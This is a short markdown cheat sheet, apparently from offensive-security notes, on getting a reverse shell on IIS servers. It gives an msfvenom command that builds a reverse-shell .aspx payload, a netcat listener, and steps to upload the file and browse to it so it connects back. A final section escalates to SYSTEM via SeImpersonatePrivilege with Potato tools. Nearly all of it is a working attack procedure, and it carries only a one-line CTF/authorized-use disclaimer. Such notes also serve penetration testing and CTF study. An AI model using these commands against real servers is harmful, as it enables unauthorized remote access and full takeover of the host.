# ASPX Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

For IIS and other Windows web servers that execute `.aspx`. Generating the payload with msfvenom is the fast path, since a hand-written ASPX stager is long and error-prone.

## Usage
Build the payload on your local box with your IP and port.

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=PORT -f aspx -o shell.aspx
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

Upload `shell.aspx` to the web root, then browse to it to fire the connection.

```
http://TARGET/shell.aspx
```

This returns a `cmd.exe` session. For a stable interactive upgrade, catch it with a Meterpreter handler instead of netcat, or pivot to a PowerShell shell from `Reverse PowerShell Shell.md`.

## Injection variant (privilege escalation)

An `.aspx` on IIS runs as the app-pool account, which usually holds `SeImpersonatePrivilege`. Land the msfvenom payload above for a foothold, confirm the privilege, then run a Potato to reach SYSTEM.

Confirm the token privilege after landing:

```cmd
whoami /priv
```

With `SeImpersonatePrivilege` present, run PrintSpoofer, GodPotato, or RoguePotato for a SYSTEM shell.
